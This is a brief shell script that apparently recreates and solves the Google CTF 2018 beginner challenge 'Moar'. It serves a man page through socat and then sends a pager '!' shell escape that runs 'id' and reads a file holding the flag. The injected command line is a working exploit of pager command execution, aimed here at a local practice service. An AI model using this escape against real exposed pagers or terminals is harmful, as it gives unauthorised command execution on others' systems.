# Google CTF 2018, Beginner's Quest: Moar. run.sh starts this in a container. First the service, one line from the archive:
socat TCP-LISTEN:1337,bind=127.0.0.1,reuseaddr,fork EXEC:"/usr/bin/man socat",pty,stderr,setsid,sigint,sane &
sleep 1
# Then the visitor. "!" tells the pager to run a command.
(sleep 1; echo; sleep 1; echo '!id; tail -1 /home/moar/disable_dmz.sh'; sleep 1) | socat - TCP:127.0.0.1:1337 | tr -d '\r' | grep -aE '^uid=|^echo CTF'
